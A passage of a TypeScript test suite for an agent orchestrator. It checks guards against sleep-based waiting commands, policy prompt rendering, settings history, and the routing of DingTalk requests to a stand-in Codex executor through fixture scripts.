  const bytes = 4 * (size + 1000) + 4096
  expect(await put({ ...config, delivery: 'z'.repeat(bytes) })).toMatchObject({ status: 400, body: { error: `Request exceeds ${bytes} bytes` } })
  expect(restarts).not.toHaveBeenCalled()
})

it('releases the database and the state directory lock when it fails to start, so it can start again in this process', async () => {
  await runtime.stop()
  const db = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
  db.prepare("UPDATE kv SET value='99' WHERE key='schema'").run()
  db.close()
  const context = () => { const ctx = new Context(); for (const [name, service] of Object.entries(services)) ctx.reflect.provide(name, service); return ctx }
  expect(() => new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())).toThrow('Unsupported orchestrator database version 99')
  const fixed = new DatabaseSync(join(directory, 'orchestrator.sqlite'))
  fixed.prepare('UPDATE kv SET value=? WHERE key=?').run(String(SCHEMA_VERSION), 'schema')
  fixed.close()
  // A lock kept by the failed start would make this throw that the lock is already held.
  runtime = new Runtime(context(), testMachine({ stateDir: directory }), vi.fn())
  await runtime.ready
  expect(runtime.store.get(KV.store.schema)).toBe(SCHEMA_VERSION)
})

it('refuses the main Session a bash command that runs sleep and a long job wait, as reports arrive by themselves', async () => {
  const bash = (command: string) => ({ name: 'bash', arguments: { command, description: 'x' } })
  const main = guards.get(runtime.masterId)!
  for (const command of ['sleep 60; echo done', 'cd x && sleep 5', 'gh pr checks 7 || sleep 30', 'echo a\nsleep 90', 'while true; do sleep 30; done',
    '(sleep 5)', '/bin/sleep 240', 'while sleep 30; do gh pr checks 7; done', 'if sleep 5; then gh pr view 7; fi', '{ sleep 60; }', '! sleep 5',
    'nohup sleep 60', 'exec sleep 60', 'time sleep 60', 'until sleep 1; do :; done', 'command sleep 5', 'env sleep 5'])
    expect(main(bash(command)), command).toMatch(/^Reports, follow_up notices, new candidates and a background job's end/)
  // A command that names sleep as data, not at a command position, runs.
  for (const command of ['gh api repos/acme/widgets/pulls', 'echo "sleep"', 'grep sleep file', 'sleeper --help', 'command -v sleep'])
    expect(main(bash(command)), command).toBeUndefined()
  // A command that asks to hold the step longer than 30 seconds, however it waits, under any preset.
  const timed = (command: string, args: { timeoutMs?: number; run_in_background?: boolean } = {}) =>
    ({ name: 'bash', arguments: { command, description: 'x', ...args } })
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 120_000 }))).toMatch(/^Reports/)
  expect(main(timed("python3 -c 'import time;time.sleep(240)'", { timeoutMs: 600_000 }))).toMatch(/^Reports/)
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 20_000 }))).toBeUndefined()
  // Under the router preset, the shell moves a command without a timeout to a background job after 5 seconds, and a job
  // wait without one ends after 5 seconds too; a longer job wait waits for nothing that arrives that way.
  expect(main(timed('gh pr checks 7 --watch'))).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true } })).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 30_000 } })).toMatch(/^Reports/)
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 5_000 } })).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j' } })).toBeUndefined()
  // A main Session created before runs under standard, whose shell waits 60 seconds by default and whose job waits last 30:
  // a command without a timeout runs in the background or names one, and a job wait names one.
  ;(agents.get(runtime.masterId) as unknown as { session: { header: { agentPreset: string } } }).session.header = { agentPreset: 'standard' }
  expect(main(timed('gh pr checks 7 --watch'))).toMatch(/^This shell waits up to 60 seconds by default: pass timeoutMs of at most 30000/)
  expect(main(timed('gh pr checks 7 --watch', { run_in_background: true }))).toBeUndefined()
  expect(main(timed('gh api repos/acme/widgets/pulls', { timeoutMs: 20_000 }))).toBeUndefined()
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true } })).toMatch(/^Reports/)
  expect(main({ name: 'job_output', arguments: { job_id: 'j', wait: true, timeout_ms: 5_000 } })).toBeUndefined()
  // The main Session's role says so.
  expect(masterPrompt).toContain('Worker reports, follow_up notices, new candidates and a background job\'s end, with its output, arrive by themselves as messages')
})

it('reads the main Session\'s preset from a registry with or without presetForSession, and takes standard\'s caps when it cannot', async () => {
  const watch = { name: 'bash', arguments: { command: 'gh pr checks 7 --watch', description: 'x' } }
  const route = { name: 'orchestrator_route', arguments: { decisions: [] } }
  const guard = async (registry: Record<string, unknown>, projections?: Record<string, unknown>) => {
    services.agentPresets = registry
    if (projections) services.sessionProjections = projections; else delete services.sessionProjections
    await (await restart()).ready
    return guards.get(runtime.masterId)!
  }
  // A released DSH's registry has no presetForSession: the projection says standard, so standard's caps apply, and the
  // other tools run.
  let main = await guard({ select: vi.fn() }, { stateOf: vi.fn((_session: unknown, key: string) => key === 'agentPreset' ? 'standard' : undefined) })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // Without the projection either, the preset it was created with counts: the router preset.
  main = await guard({ select: vi.fn() })
  expect([main(route), main(watch)]).toEqual([undefined, undefined])
  // The registry says standard though the Session was created with the router preset: standard's caps apply.
  main = await guard({ select: vi.fn(), presetForSession: () => 'standard' })
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
  // A registry that fails is read as standard, the safer caps, and the guard does not throw.
  main = await guard({ select: vi.fn(), presetForSession: () => { throw new Error('no projection') } })
  expect(main(route)).toBeUndefined()
  expect(main(watch)).toMatch(/^This shell waits up to 60 seconds by default/)
})

it('shows the settings history when one revision holds values its Source kind no longer accepts, without that revision\'s changes', async () => {
  const settings = runtime.store.settings()
  await runtime.settings.save('executor', { ...settings.executor, maxWorkers: 4 }, runtime.store.blockRevision('executor'), 'panel')
  await runtime.settings.save('executor', { ...runtime.store.settings().executor, maxWorkers: 5 }, runtime.store.blockRevision('executor'), 'panel')
  // A revision the migration left as an earlier version wrote it, which the Feishu kind's schema rejects.
  const revision = runtime.store.get(KV.settings.revision)!
  const stored = runtime.store.get(KV.settings.version(revision - 1))!
  runtime.store.set(KV.settings.version(revision - 1), { ...stored, settings: { ...stored.settings,
    sources: { ...stored.settings.sources, feishu: { enabled: true, config: { readPageSize: 'many' } } } } })
  const history = policyHistory(runtime.store, runtime.sources, policyVersion(runtime.store.settings()))
  expect(history.items.slice(0, 2)).toEqual([expect.objectContaining({ revision, changes: null }), expect.objectContaining({ revision: revision - 1, changes: null })])
  expect(history.items[2]).toMatchObject({ revision: revision - 2 })
})

it('ends the main Session\'s prompt with its Policy section, each rule on one line, and says orchestrator_eval holds no rules', async () => {
  const settings = runtime.store.settings()
  const rules = settings.policy.rules.map(rule => rule.id === 'copy'
    ? { ...rule, name: 'Copy\nfixes', instruction: 'Fix typos.\n- Keep the tone.\n\n## Not a heading' } : rule)
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const prompt = (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = prompt.slice(prompt.indexOf('## Policy'))
  // Nothing follows the section, whose lines after its head are exactly the enabled rules.
  expect(policy.trimEnd().split('\n').slice(2)).toEqual(runtime.store.settings().policy.rules.filter(rule => rule.enabled)
    .map(rule => rule.id === 'copy' ? '- Copy fixes (copy): Fix typos. - Keep the tone. ## Not a heading' : `- ${rule.name} (${rule.id}): ${rule.instruction}`))
  expect(prompt.indexOf('## Policy')).toBeGreaterThan(prompt.indexOf('Execution environment'))
  expect((tools.get(runtime.masterId)!.get('orchestrator_eval') as unknown as { description: string }).description).not.toMatch(/rules/)
})

it('keeps the Policy the main Session judges by in its prompt, after admission and the rest, as the latest save left it', async () => {
  const prompt = () => (sections.get(runtime.masterId)!.text as (context: object) => string)({})
  const policy = () => { const text = prompt(), at = text.indexOf('## Policy'); return text.slice(at, text.indexOf('\n\n', at)) }
  const settings = runtime.store.settings()
  const line = (rule: { id: string; name: string; instruction: string }) => `- ${rule.name} (${rule.id}): ${rule.instruction}`
  expect(prompt().indexOf('## Policy')).toBeGreaterThan(prompt().indexOf('Assess proactive candidates yourself'))
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(settings.policy.rules.filter(rule => rule.enabled).map(line))
  expect(policy()).toContain(`Policy version ${policyVersion(settings)}; accept mode ${settings.eval.mode}.`)
  // The rules govern proactive candidates only; read beside an explicit request, they must not be taken to refuse it.
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only: an explicit request is routed as dispatch says, in any mode and whatever the rules.')
  // A save changes it from the next request: one rule disabled, the other's instruction changed.
  const rules = settings.policy.rules.map(rule => rule.id === 'copy' ? { ...rule, instruction: `${rule.instruction} Keep it short.` } : { ...rule, enabled: false })
  await runtime.settings.save('policy', { ...settings.policy, rules }, runtime.store.blockRevision('policy'), 'panel')
  const saved = runtime.store.settings()
  expect(policy()).toContain(`Policy version ${policyVersion(saved)}`)
  expect(policy().split('\n').filter(item => item.startsWith('- '))).toEqual(rules.filter(rule => rule.enabled).map(line))
  // With no rule enabled, a proactive candidate can only be ignored.
  await runtime.settings.save('policy', { ...saved.policy, rules: rules.map(rule => ({ ...rule, enabled: false })) }, runtime.store.blockRevision('policy'), 'panel')
  expect(policy()).toContain('No rule is enabled: a proactive candidate can only be ignored.')
  expect(policy()).toContain('The accept mode and the rules decide proactive candidates only')
})

const from = '2026-11-21T01:00:00.000Z'
function dingTalkMessage(messageId: string, overrides: Partial<DingTalkMessage> = {}): DingTalkMessage {
  return {
    conversationId: 'pilot-chat', senderId: 'pilot-alice', human: true, at: from, addressed: 'mention', messageId,
    text: '请查资料不完整的原因。',
    ...overrides,
  }
}
const DIRECT_THREAD = '0b6a8f6e-3c1d-4f7a-9e2b-5d4c3b2a1f00'
/** Start with direct Codex execution against a stand-in Bridge whose dispatched turn keeps running, or ends with `final`. */
async function startDirect(machine: Partial<Machine> = {}, final?: string, idle = false): Promise<string> {
  const root = join(realpathSync(directory), 'coding')
  const workspace = join(root, 'fixture')
  mkdirSync(workspace, { recursive: true })
  const launcher = join(directory, 'codex-direct.mjs')
  const calls = join(directory, 'codex-direct-calls.jsonl')
  writeFileSync(launcher, `
    import { appendFileSync, readFileSync } from 'node:fs'
    import { createInterface } from 'node:readline'
    const calls = ${JSON.stringify(calls)}
    const workspace = ${JSON.stringify(workspace)}
    const threadId = ${JSON.stringify(DIRECT_THREAD)}
    const final = ${JSON.stringify(final ?? null)}
    const result = (id, value) => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', id, result: value }) + '\\n')
    for await (const line of createInterface({ input: process.stdin })) {
      const { id, method, params } = JSON.parse(line)
      if (method === 'initialize') {
        result(id, { protocolVersion: params.protocolVersion, capabilities: { tools: {} }, serverInfo: { name: 'fixture', version: '1' } })
        continue
      }
      if (method !== 'tools/call') continue
      const { name, arguments: args } = params
      let value
      if (name === 'list_codex_projects') value = { projects: [{ path: workspace, label: 'Fixture' }] }
      if (name === 'start_codex_thread' || name === 'send_to_codex_thread') {
        appendFileSync(calls, JSON.stringify({ prompt: args.prompt }) + '\\n')
        value = { threadId, deliveryId: threadId, deliveryStatus: 'accepted' }
      }
      if (name === 'read_codex_thread') {
        let requests = []
        try { requests = readFileSync(calls, 'utf8').trim().split('\\n').map(JSON.parse) } catch {}
        value = { thread: { id: threadId, hostId: 'local', cwd: workspace, status: { type: ${idle ? "'idle'" : "'active'"} } },
          turns: requests.map(({ prompt }, i) => ({ id: 'turn-' + i, status: final === null ? 'inProgress' : 'completed',
            items: [{ type: 'userMessage', content: [{ text: prompt }] },
              ...(final === null ? [] : [{ type: 'agentMessage', phase: 'final_answer', text: final }])] })) }
      }
      result(id, { content: [], structuredContent: value })
    }
  `)
  await restart({ codexConsumptionMode:'legacy', dingTalkIsolatedRouting: false, ...machine, codexExecutor: { external: { node: process.execPath, launcher }, inputQuietMs: 0, workspaces: [root],
    dingTalkCli: '/usr/bin/false', dingTalkProfile: 'test:direct' } })
  await runtime.ready
  return workspace
}
async function acceptDirect(workspace: string, message = dingTalkMessage('original'), title = '测试环境排障'): Promise<string> {
  expect(runtime.receiveDingTalk(message)).toBe('stored')
  await runtime.idle()
  const triggerId = key('dingtalk', message.conversationId, message.messageId)
  const result = await route({ kind: 'accept', trigger_id: triggerId, codex_workspace: workspace, title,
    acknowledgement: '收到，核对该请求的测试日志。' })
  const ticketId = (result.ticket as { ticket_id: string }).ticket_id
  expect(runtime.store.tickets.get(ticketId)?.executionTarget).toBe('codex')
  return ticketId
}
it('archives only settled internal SuperAgent review sessions while preserving user histories', async () => {
  const ctx = new Context()
  const background = new ReviewAgent(ctx, directory, new AbortController().signal)
  const done = background.sessionId('matters-done', 1)
  const queued = background.sessionId('audit-queued', 1)
  const user = 'my-working-session'
  const cwd = (id: string) => join(directory, 'review-workspaces', id)
  const rows = [
    { id: done, cwd: cwd(done), agentPreset: 'dsh-superagent-review' },
    { id: queued, cwd: cwd(queued), agentPreset: 'dsh-superagent-review' },
    { id: user, cwd: cwd(user), agentPreset: 'standard' },
  ]
  const archived: string[] = []
  const collect = vi.fn(async (id: string) => { archived.push(id) })
  const drop = vi.fn(async () => true)
  const workspace = (id: string) => ({ id, path: cwd(id), title: id, sessionIds: [id] })
  ctx.reflect.provide('agents', new Map())
  ctx.reflect.provide('sessionPersistence', { list: async () => rows.map(header => ({ header })) })
  ctx.reflect.provide('workspaceRegistry', { archivedSessionIds: archived, archiveSession: collect, delete: drop,
    list: () => [workspace(done), workspace(queued), workspace(user)] })
  await background.archiveFinished(new Set([queued]))
  expect(collect.mock.calls).toEqual([[done]])
  expect(drop.mock.calls).toEqual([[done]])
  expect(archived).not.toContain(user)
})

it('replays an explicitly selected Codex day through the unified assessment without creating a dispatch',async()=>{
  const vault=join(directory,'memory-vault')
  for(const name of ['.obsidian','short-term','long-term/entries']) mkdirSync(join(vault,name),{recursive:true})
  writeFileSync(join(vault,'.superagent-memory-v1'),'SuperAgent Memory v1\n')
  const now=Date.parse('2026-12-02T04:00:00Z')
  vi.spyOn(Date,'now').mockReturnValue(now)
  const activity={threadId:'61c4102d-7e8a-4bbb-9935-126ec5aee398',turnId:'turn-1',workspace:directory,
    title:'核对视频尺寸',state:'running' as const,at:new Date(now).toISOString(),progress:'已定位尺寸校验'}
  vi.spyOn(Collection.prototype,'codexActivities').mockResolvedValue([activity])
  const access={source:'codex' as const,connection:'fixture',generation:'fixture',principal:'fixture',waterline:1}
  const message={kind:'message' as const,ref:{source:'codex' as const,connection:'fixture',id:'message-1'},conversationId:activity.threadId,
    workspace:directory,self:true,role:'user' as const,sender:{type:'person' as const},seq:1,occurredAt:now,observedAt:now,partial:false,
    parts:[{type:'text' as const,text:activity.progress}],deleted:null}
  vi.spyOn(Collection.prototype,'assessmentAccess').mockImplementation(async source=>source==='codex'?access:undefined)
  vi.spyOn(Collection.prototype,'normalizedChanges').mockResolvedValue({next:1,items:[message]})
  vi.spyOn(Collection.prototype,'normalizedAtMany').mockResolvedValue(new Map([[1,message]]))
  vi.spyOn(Collection.prototype,'normalizedContext').mockResolvedValue([])
  vi.spyOn(ReviewAgent.prototype,'evaluateMessages').mockImplementation(async (_model,input)=>{
    const {inputs}=input as {inputs:{id:string;text:string}[]}
    return {fragments:inputs.map(row=>({input:row.id,start:0,end:row.text.length,outcome:'new',target:'video',
      title:activity.title,progress:activity.progress,action:'wait',next:'等待样本',commitment:row.text,reason:'回填记录',references:[]}))}
  })
  await restart({memoryVaultPath:vault,codexProjectPaths:[directory]})
  await runtime.ready
  const assessment=runtime['collection'].assessment!
  assessment.stop()
  await assessment.tick()
  expect((await api('POST','memory/codex/backfill',{day:'2026-12-02',threadId:'other-thread'})).body).toMatchObject({queued:0})
  expect((await api('POST','memory/codex/backfill',{day:'2026-12-02',threadId:activity.threadId})).body).toMatchObject({queued:1})
  expect((await api('POST','memory/codex/backfill',{day:'2026-12-02'})).body).toMatchObject({queued:0})
  await assessment.tick()
  expect(new MatterMemory(runtime.store).list()).toMatchObject([{title:activity.title,tracking:'record',action:'none'}])
  expect(runtime.store.tickets.open()).toEqual([])
  expect(await runTool(runtime.masterId,'orchestrator_memory_codex',{})).toEqual({activities:[activity]})
  expect(readdirSync(join(vault,'short-term'))).toEqual([])
})

it('accepts a formal DingTalk ticket directly into Codex and continues its original conversation', async () => {
  const codingRoot = join(realpathSync(directory), 'coding')
  const workspace = join(codingRoot, 'fubei-payment- callback')
  const outside = join(realpathSync(directory), 'coding-outside')
  mkdirSync(workspace, { recursive: true })
  mkdirSync(outside)
  const original = vi.spyOn(codexHistory, 'localCodexTerminalTurn').mockImplementation(async (_workspace, _thread, turn) =>
    ({ status: 'completed', final: turn === 'turn-0' ? '验收检查已运行，等待确认目标环境结果。' : '尚缺生产复测任务号' }))
  const threadId = '61c4102d-7e8a-4bbb-9935-126ec5aee398'
  const launcher = join(directory, 'codex-fixture.mjs')
  const calls = join(directory, 'codex-calls.jsonl')
  const code = `
    import { appendFileSync, readFileSync } from 'node:fs'
    import { createInterface } from 'node:readline'
    const file = ${JSON.stringify(calls)}
    const workspace = ${JSON.stringify(workspace)}
    const threadId = ${JSON.stringify(threadId)}
    const result = (id, value) => process.stdout.write(JSON.stringify({ jsonrpc: '2.0', id, result: value }) + '\\n')
    for await (const line of createInterface({ input: process.stdin })) {
      const {id, method, params} = JSON.parse(line)
      if (method === 'initialize') {
        result(id, {protocolVersion: params.protocolVersion, capabilities: {tools: {}}, serverInfo: {name:'fixture',version:'1'}})
        continue
      }
      if (method !== 'tools/call') continue
      const { name, arguments: args } = params
      let value
      if (name === 'list_codex_projects') value = { projects: [{ path: workspace, label: 'Fixture' }, { path: ${JSON.stringify(outside)}, label: 'Outside' }] }
      if (name === 'start_codex_thread' || name === 'send_to_codex_thread') {
        appendFileSync(file, JSON.stringify({ name, threadId: args.threadId, prompt: args.prompt }) + '\\n')
        value = { threadId, deliveryId: threadId, deliveryStatus: 'accepted' }
      }
      if (name === 'read_codex_thread') {
        let requests = []
        try { requests = readFileSync(file, 'utf8').trim().split('\\n').map(JSON.parse) } catch {}
        value = { thread: { id: threadId, hostId:'local', cwd: workspace, status: {type:'idle'} },
          turns: requests.map(({prompt}, i) => ({id: 'turn-' + i, status: i === 2 ? 'failed' : 'completed', items:[
            {type:'userMessage',content:[{text:prompt}]},
            {type:'agentMessage',phase:'final_answer',text: i === 0 ? '验收检查已运行，等待确认目标环境结果。'
              : 'DSH_RESULT ' + JSON.stringify({outcome:'completed',summary:'尚缺生产复测任务号',evidence:{ task: 'fixture' }})}
          ]})) }
      }
      result(id,{content:[],structuredContent:value})
    }
  `
  writeFileSync(launcher, code)
  const vault = join(directory, 'memory-vault')
  for (const name of ['.obsidian', 'short-term', 'long-term/entries']) mkdirSync(join(vault, name), { recursive: true })
  writeFileSync(join(vault, '.superagent-memory-v1'), 'SuperAgent Memory v1\n')
  const conversationNote = (conversationId: string) =>
    join(vault, 'short-term/conversations', `${key('dingtalk-conversation-memory', conversationId)}.md`)
  const machine = { codexConsumptionMode:'legacy' as const, memoryVaultPath: vault, dingTalkIsolatedRouting: false, codexExecutor: { external: { node: process.execPath, launcher }, inputQuietMs: 0, workspaces: [codingRoot],
    dingTalkCli: '/usr/bin/false', dingTalkProfile: 'test:codex-executor' } }
  await restart(machine)
  await runtime.ready
  expect(tools.get(runtime.masterId)?.has('orchestrator_hifox_agents')).toBe(false)
  for (let index = 0; index < 22; index++) {
    expect(runtime.receiveDingTalk(dingTalkMessage(`rolling-${index}`, { conversationId: 'busy-group',
      addressed: undefined, at: new Date(Date.parse(from) + index * 1000).toISOString(), text: `群聊记录 ${index}` }))).toBe('stored')
  }
  expect(runtime.receiveDingTalk(dingTalkMessage('private', { conversationId: 'private-chat',
    addressed: 'direct', text: '私聊记录' }))).toBe('stored')
  const initial = dingTalkMessage('codex-direct')
  const triggerId = key('dingtalk', initial.conversationId, initial.messageId)
  const contextMessage = dingTalkMessage('routing-context', { addressed: undefined,
    at: new Date(Date.parse(from) - 1000).toISOString(), text: '口播生成已关闭推理，featureId 已接入' })
  expect(runtime.receiveDingTalk(contextMessage)).toBe('stored')
  const { addressed: _, ...ordinary } = initial
  expect(runtime.receiveDingTalk(ordinary)).toBe('stored')
  await runtime.idle()
  expect(existsSync(conversationNote('busy-group'))).toBe(false)
  expect(existsSync(conversationNote('private-chat'))).toBe(false)
  expect(runtime.store.triggers.get(triggerId)).not.toHaveProperty('addressed')
  expect(runtime.engine.candidate(triggerId)).toBeUndefined()
  expect(runtime.store.triggers.disposition(triggerId)).toMatchObject({ recordedOnly: true, fanout: [] })
  expect(runtime.store.read.dingTalkConversation('pilot-chat', 4)).toContainEqual(expect.objectContaining({ id: triggerId }))
  expect(runtime.store.tickets.list()).toHaveLength(0)
  expect(runtime.store.read.dingTalkConversation('busy-group', 3)).toHaveLength(3)
  mkdirSync(join(vault, 'short-term/conversations'))
  writeFileSync(join(vault, 'short-term/conversations/私人笔记.md'), '保留我自己的笔记')
  writeFileSync(conversationNote('busy-group'), '---\nsource: dingtalk\nconversation_id: busy-group\n---\n\n# 钉钉会话短期记忆\n\n群聊记录 21')
  await restart(machine)
  await runtime.ready
  await runtime.idle()
  expect(existsSync(conversationNote('busy-group'))).toBe(false)
  expect(readFileSync(join(vault, 'short-term/conversations/私人笔记.md'), 'utf8')).toBe('保留我自己的笔记')
  expect(runtime.store.read.dingTalkConversation('busy-group', 3)).toHaveLength(3)
  expect(runtime.receiveDingTalk({ ...initial, senderId: 'different-sender' })).toBe('duplicate')
  expect(runtime.receiveDingTalk(initial)).toBe('stored')
  expect(runtime.receiveDingTalk(initial)).toBe('duplicate')
  expect(runtime.receiveDingTalk(ordinary)).toBe('duplicate')
  await runtime.idle()
  expect(runtime.engine.candidate(triggerId)?.strength).toBe('explicit')
  expect(runtime.store.triggers.disposition(triggerId)).not.toHaveProperty('recordedOnly')
  expect(await runTool(runtime.masterId, 'orchestrator_dingtalk_context', { trigger_id: triggerId })).toMatchObject({
    preceding_messages: [{ message_id: 'routing-context', text: contextMessage.text }],
  })
  const memory = await runTool(runtime.masterId, 'orchestrator_matters', {})
  expect(memory.evidence).toEqual([])
  expect(runtime.store.tickets.list()).toHaveLength(0)
  expect(existsSync(join(vault, 'short-term/当前事项.md'))).toBe(false)
  expect(await runTool(runtime.masterId, 'orchestrator_codex_projects', { trigger_id: triggerId }))
    .toEqual({ projects: [{ path: workspace, label: 'Fixture' }] })
  const decided = await route({ kind: 'accept', trigger_id: triggerId, codex_workspace: workspace,
    title: '测试 Codex 发布验收', acknowledgement: '核对 Codex 项目并检查证据。',
    memory_progress: '待核对发布证据', memory_next: '检查验收结果' })
  const ticketId = (decided.ticket as { ticket_id: string }).ticket_id
  expect((await runTool(runtime.masterId, 'orchestrator_matters', {})).items).toMatchObject([
    { ticketId, progress: '待核对发布证据', next: '检查验收结果' },
  ])
  expect(runtime.store.tickets.get(ticketId)).toMatchObject({ executionTarget: 'codex',
    assignments: [{ report: { state: 'review', summary: expect.stringContaining('验收检查已运行，等待确认目标环境结果。') } }] })
  expect(runtime.store.tickets.get(ticketId)?.ended).toBeUndefined()
  expect((await api('GET', `tickets/${ticketId}`)).body).toMatchObject({ codex: { workspace, threadId, turnId: 'turn-0', state: 'review' } })
  const legacy = runtime.store.tickets.get(ticketId)!
  legacy.assignments[0]!.report!.state = 'blocked'
  runtime.store.tickets.save(legacy)
  runtime.store.db.prepare("UPDATE codex_ticket_binding SET value = json_remove(value, '$.reviewChecked', '$.acceptanceTurn') WHERE ticket = ?").run(ticketId)
  await restart(machine)
  await runtime.ready
  await runtime.idle()
  expect(runtime.store.tickets.get(ticketId)?.assignments[0]?.report?.state).toBe('review')
  const originalReads = original.mock.calls.length
  await restart(machine)
  await runtime.ready
  await runtime.idle()
  expect(runtime.effects.pending('codex-acceptance')).toBe(false)
  expect(original.mock.calls).toHaveLength(originalReads)
  expect(readFileSync(calls, 'utf8').trim().split('\n')).toHaveLength(1)
  const followup = dingTalkMessage('codex-continue', { replyToMessageId: initial.messageId, text: '继续核对另一个样本。' })
  const { addressed: _mention, ...ordinaryFollowup } = followup
  expect(runtime.receiveDingTalk(ordinaryFollowup)).toBe('stored')
  await runtime.idle()
  const followupId = key('dingtalk', followup.conversationId, followup.messageId)
  expect(runtime.store.triggers.disposition(followupId)).toMatchObject({ fanout: [ticketId] })
  expect(runtime.engine.candidate(followupId)).toBeUndefined()
  expect(deliveries.mock.calls.some(([delivery]) => delivery.text.includes('"kind":"follow_up"') && delivery.text.includes(followupId))).toBe(false)
  expect(runtime.receiveDingTalk(followup)).toBe('stored')
  expect(runtime.receiveDingTalk(followup)).toBe('duplicate')
  await runtime.idle()
  expect(runtime.store.tickets.get(ticketId)).toMatchObject({ assignments: [{ report: { state: 'review' } }] })
  expect(runtime.store.tickets.get(ticketId)?.ended).toBeUndefined()
  for (const [id, overrides] of [
    ['id-only', { text: `工单 ${ticketId} 再看看` }],
    ['future-test', { text: `工单 ${ticketId} 是否测试通过？` }],
    ['other-conversation', { conversationId: 'busy-group', text: `工单 ${ticketId} 复测通过` }],
    ['waiting-result', { text: `工单 ${ticketId} 复测通过` }],
  ] as const) {
    const message = dingTalkMessage(id, { addressed: undefined, at: new Date().toISOString(), ...overrides })
    const inputId = key('dingtalk', message.conversationId, message.messageId)
    expect(runtime.receiveDingTalk(message)).toBe('stored')
    await runtime.idle()
    if (id === 'waiting-result') {
      expect(runtime.engine.candidate(inputId)?.strength).toBe('inferred')
      expect(runtime.store.triggers.disposition(inputId)).toMatchObject({ fanout: [] })
      expect(deliveries.mock.calls.some(([delivery]) => delivery.text.includes(inputId) && delivery.text.includes('"result_for_ticket"'))).toBe(true)
    } else {
      expect(runtime.engine.candidate(inputId)).toBeUndefined()
      expect(runtime.store.triggers.disposition(inputId)).toMatchObject({ recordedOnly: true, fanout: [] })
    }
  }
  const directFollowup = dingTalkMessage('unquoted-direct-followup', { addressed: 'direct',
    at: new Date().toISOString(), text: '暂存本地改动，然后创建分支。' })
  const directFollowupId = key('dingtalk', directFollowup.conversationId, directFollowup.messageId)
  expect(runtime.receiveDingTalk(directFollowup)).toBe('stored')
  await runtime.idle()
  expect(deliveries.mock.calls.some(([delivery]) => delivery.text.includes(directFollowupId)
    && delivery.text.includes('"open_dingtalk_work"') && delivery.text.includes(ticketId))).toBe(true)
  expect(await runTool(runtime.masterId, 'orchestrator_dingtalk_context', { trigger_id: directFollowupId })).toMatchObject({
    open_dingtalk_work: [{ ticket_id: ticketId, same_conversation: true, same_requester: true, source_request: `trigger/${triggerId}` }],
  })
  const separate = { kind: 'accept', trigger_id: directFollowupId, codex_workspace: workspace,
    title: '检查样本生成', acknowledgement: '核对刚才样本的生成结果。' }
  await expect(route(separate)).rejects.toThrow('Review the current open DingTalk work')
  await expect(route({ ...separate, reviewed_ticket_ids: ['stale-ticket'], reason: '检查结果' }))
    .rejects.toThrow('Review the current open DingTalk work')
  const directThread = runtime.engine.candidate(directFollowupId)!.thread.key
  await expect(route({ kind: 'attach', trigger_id: directFollowupId, ticket_id: ticketId }))
    .rejects.toThrow('verified message thread')
  expect(await route({ kind: 'attach', trigger_id: directFollowupId, ticket_id: ticketId,
    note: '核对上一步处理的同一个样本。' })).toMatchObject({ ticket: { ticket_id: ticketId } })
  expect(runtime.store.threads.get(directThread)?.subscriptions).toEqual([])
  expect(runtime.store.triggers.disposition(directFollowupId)?.fanout).toEqual([ticketId])
  expect(runtime.store.tickets.list()).toHaveLength(1)
  expect(runtime.store.tickets.get(ticketId)?.assignments.at(-1)?.report?.state).toBe('failed')
  await expect(route({ kind: 'attach', trigger_id: directFollowupId, ticket_id: ticketId,
    note: '核对上一步处理的同一个样本。' })).rejects.toThrow('verified message thread')
  const poll = (messageId: string, text: string, senderId = initial.senderId) => {
    const id = key('dingtalk', initial.conversationId, messageId)
    const at = new Date().toISOString()
    runtime.store.db.prepare('INSERT INTO dingtalk_memory_pull (id, conversation, at, value) VALUES (?, ?, ?, ?)')
      .run(id, initial.conversationId, at, JSON.stringify({ id, at, text, kind: 'group',
        meta: { conversationId: initial.conversationId, messageId, senderId, threadRootId: messageId, quotedMessageId: initial.messageId } }))
    runtime.effects.enqueue('dingtalk-memory-review', id, { messageId: id })
    return id
  }
  const applyMemory = (evidenceId: string, action: 'continue' | 'close') => runTool(runtime.masterId, 'orchestrator_memory_decide',
    { ticket_id: ticketId, evidence_id: evidenceId, action })
  const evidence = '线上已发布，生产复测任务号验收-42。'
  const proof = poll('codex-pulled', evidence)
  await runtime.idle()
  expect(deliveries.mock.calls.some(([delivery]) => /\[Current matters\]|\[Task Run · DingTalk memory\]/u.test(delivery.text))).toBe(false)
  expect(runtime.effects.pending('matter-memory-review', 'current')).toBe(false)
  expect(runtime.store.read.dingTalkPulledProgress(ticketId, 8)).toEqual([])
  expect(await applyMemory(proof, 'close')).toEqual({ result: 'ineligible' })
  expect((await runTool(runtime.masterId, 'orchestrator_matters', {})).evidence).toEqual([])
  expect(await applyMemory(proof, 'continue')).toEqual({ result: 'ineligible' })
  expect(runtime.receiveDingTalk(dingTalkMessage('codex-pulled', { addressed: undefined, text: evidence,replyToMessageId:initial.messageId,at:new Date().toISOString() }))).toBe('stored')
  expect(runtime.receiveDingTalk(dingTalkMessage('codex-pulled', { addressed: undefined, text: evidence }))).toBe('duplicate')
  await runtime.idle()
  expect(new MatterMemory(runtime.store).list().filter(note => note.ticketId === ticketId)).toHaveLength(1)
  const confirmation = '我确认了，正式成功了'
  const otherId = poll('different-requester', confirmation, 'different-sender')
  const completionId = poll('codex-confirm', confirmation)
  await runtime.idle()
  expect(await applyMemory(otherId, 'close')).toEqual({ result: 'ineligible' })
  expect(await applyMemory(completionId, 'close')).toEqual({ result: 'ineligible' })
